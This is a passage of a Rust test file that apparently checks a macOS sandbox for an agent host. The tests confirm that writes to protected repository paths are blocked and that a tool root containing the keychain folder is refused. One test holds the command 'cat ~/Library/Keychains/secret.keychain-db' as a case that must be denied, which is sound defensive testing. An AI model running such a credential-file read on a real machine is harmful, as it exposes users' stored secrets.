        "echo x > repos/octo/widgets/README",
    ] {
        let (code, output) = run_to_exit(&relay, script).await;
        assert_ne!(code, 0, "{script}: {output}");
        assert!(
            output.contains("Operation not permitted"),
            "{script}: {output}"
        );
    }
    // The files themselves are still the person's to work on.
    let (code, output) = run_to_exit(
        &relay,
        "echo hi > worktrees/octo/widgets/fix/notes.md && echo hi > c/2026-09-25/seatbelt/notes.md",
    )
    .await;
    assert_eq!(code, 0, "{output}");
    op(&relay, "workspace.close", json!({})).await.unwrap();
}

/// A CLI root that holds a denied path -- here `~/Library`, with the
/// keychains in it -- would make the path readable, since the CLI's read
/// comes after the denials. The host refuses it.
#[test]
fn a_cli_root_holding_a_credential_folder_is_refused() {
    let mut sandbox = sandbox();
    let library = sandbox.home.join("Library");
    std::fs::create_dir_all(library.join("Keychains")).unwrap();
    std::fs::write(library.join("Keychains/secret.keychain-db"), "SECRET").unwrap();
    std::fs::create_dir_all(library.join("bin")).unwrap();
    std::fs::write(library.join("bin/lemma"), "#!/bin/sh\n").unwrap();
    let admitted = lemma_agent_host::host_exec::seatbelt::lemma_cli_root(
        library.to_str().unwrap(),
        &sandbox.home,
    );
    assert_eq!(admitted, None);
    sandbox.confinement.lemma_cli = admitted;
    sandbox.is_denied("cat ~/Library/Keychains/secret.keychain-db");
}
